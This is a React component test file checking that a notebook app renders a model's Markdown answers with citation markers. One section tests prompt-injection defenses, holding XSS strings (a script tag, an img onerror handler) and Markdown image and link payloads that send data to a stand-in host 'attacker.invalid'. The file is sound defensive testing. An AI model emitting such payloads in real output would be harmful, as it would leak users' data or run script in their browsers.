// @vitest-environment jsdom
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type { Citation } from '@/lib/notebooks/notebookStore'
import { AnswerWithCitations } from './answerWithCitations'

afterEach(cleanup)

let written = 0

const aCitation = (overrides: Partial<Citation> = {}): Citation => ({
  id: `citation-${(written += 1)}`,
  source: { id: 'src-notes', title: 'Aqueduct maintenance', kind: 'TEXT' },
  pageNumber: null,
  citedText: 'were laid in courses of tufa',
  startIndex: 0,
  endIndex: 0,
  ...overrides,
})

function renderAnswer(body: string, citations: Citation[] = []) {
  const onOpenCitation = vi.fn()

  const { container } = render(
    <AnswerWithCitations body={body} citations={citations} onOpenCitation={onOpenCitation} />,
  )

  return { container, onOpenCitation }
}

describe('an answer the model wrote in Markdown', () => {
  it('is read as Markdown rather than shown as the characters it is written in', () => {
    const { container } = renderAnswer('Roman engineers built **the arches** of it.')

    expect(container.querySelector('strong')?.textContent).toBe('the arches')
    expect(container.textContent).not.toContain('**')
  })

  it('lays a list out as a list, which is most of what makes a long answer readable', () => {
    const { container } = renderAnswer('The stages:\n\n- Survey the fall\n- Lay the channel\n')

    expect(container.querySelectorAll('li')).toHaveLength(2)
    expect(container.querySelectorAll('li')[0].textContent).toBe('Survey the fall')
  })

  it('gives a heading its own weight, and a fenced block its own block', () => {
    const { container } = renderAnswer('## Construction\n\n```\ntufa\n```\n')

    // Ranked below the pane's own "Conversation" heading rather than at the level the model
    // wrote: an answer sits inside that section, and a document whose outline says otherwise is
    // one a screen reader walks wrongly.
    expect(container.querySelector('h3')?.textContent).toBe('Construction')
    expect(container.querySelector('h1, h2')).toBeNull()
    expect(container.querySelector('pre code')?.textContent).toContain('tufa')
  })

  it('reads a table, which is how the model lays out a comparison', () => {
    const { container } = renderAnswer('| Span | Fall |\n| --- | --- |\n| 10 m | 2 cm |\n')

    expect(container.querySelector('table')).not.toBeNull()
    expect(container.querySelectorAll('td')[1].textContent).toBe('2 cm')
  })
})

/**
 * An answer is what the model wrote, and a source somebody stored can address the model - the
 * residual risk the architecture notes call prompt injection. Rendering that as rich content is
 * what these hold the line on: nothing in an answer becomes markup, and nothing in it reaches the
 * network on its own.
 */
describe('an answer carrying something a browser would act on', () => {
  it('renders raw HTML as the text it is, so a script tag in an answer is prose', () => {
    const { container } = renderAnswer('Look: <script>alert(1)</script> and <b>bold</b>.')

    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
    expect(container.textContent).toContain('<script>alert(1)</script>')
  })

  it('renders an image as its description, so nothing is fetched without a reader asking', () => {
    const { container } = renderAnswer('![the aqueduct](https://attacker.invalid/?q=leak)')

    expect(container.querySelector('img')).toBeNull()
    expect(container.textContent).toContain('the aqueduct')
    expect(container.innerHTML).not.toContain('attacker.invalid')
  })

  it('renders a link as its text, so there is nothing in an answer to follow anywhere', () => {
    const { container } = renderAnswer('See [the survey](https://attacker.invalid/steal).')

    expect(container.querySelector('a')).toBeNull()
    expect(container.textContent).toContain('the survey')
    expect(container.innerHTML).not.toContain('attacker.invalid')
  })

  it('renders an inline HTML event handler as text too, wherever it is written', () => {
    const { container } = renderAnswer('<img src=x onerror="alert(1)">')

    expect(container.querySelector('img')).toBeNull()
    // Nothing carries it as an attribute; it is on the screen as the characters the model wrote,
    // which is what the escaping in the markup says.
    expect(container.querySelector('[onerror]')).toBeNull()
    expect(container.textContent).toBe('<img src=x onerror="alert(1)">')
  })
})

describe('a marker on a Markdown answer', () => {
  const built = 'Roman engineers built them. They used tufa.'

  it('stands where the stretch it grounds ends, inside the prose rather than after it', () => {
    const { container } = renderAnswer(built, [
      aCitation({ endIndex: 27 }),
      aCitation({ endIndex: built.length }),
    ])

    expect(container.querySelector('p')?.textContent).toBe(
      'Roman engineers built them.1 They used tufa.2',
    )
  })

  it('stands inside the emphasis it falls in rather than breaking it open', () => {
    // Twenty-two bytes is the end of `built them.` inside the emphasis, which a marker spliced
    // into the answer's own text would have cut in half.
    const { container } = renderAnswer('Roman *engineers built them.* They used tufa.', [
      aCitation({ endIndex: 28 }),
    ])

    expect(container.querySelector('em')?.textContent).toBe('engineers built them.1')
  })

  it('stays in the list item it belongs to rather than leaving the list', () => {
    const { container } = renderAnswer('- Survey the fall\n- Lay the channel\n', [
      aCitation({ endIndex: 19 }),
    ])

    expect(container.querySelectorAll('li')[0].textContent).toBe('Survey the fall1')
  })

  it('is still reachable when its stretch ends somewhere no prose is, such as a fenced block', () => {
    const { container } = renderAnswer('They wrote:\n\n```\ntufa\n```\n', [
      aCitation({ endIndex: 20 }),
    ])

    expect(container.querySelector('pre code')?.textContent).toContain('tufa')
    expect(screen.getByRole('button', { name: 'Citation 1' })).toBeDefined()
  })

  it('opens what it points at when a reader presses it', () => {
    const citation = aCitation({ endIndex: 27 })
    const { onOpenCitation } = renderAnswer(built, [citation])

    fireEvent.click(screen.getByRole('button', { name: 'Citation 1' }))

    expect(onOpenCitation).toHaveBeenCalledWith({ number: 1, citation })
  })

  it('stands beside the one before it when two stretches end at the same place', () => {
    const { container } = renderAnswer(built, [
      aCitation({ endIndex: 27 }),
      aCitation({ endIndex: 27 }),
    ])

    expect(container.querySelector('p')?.textContent).toBe(
      'Roman engineers built them.12 They used tufa.',
    )
  })
})
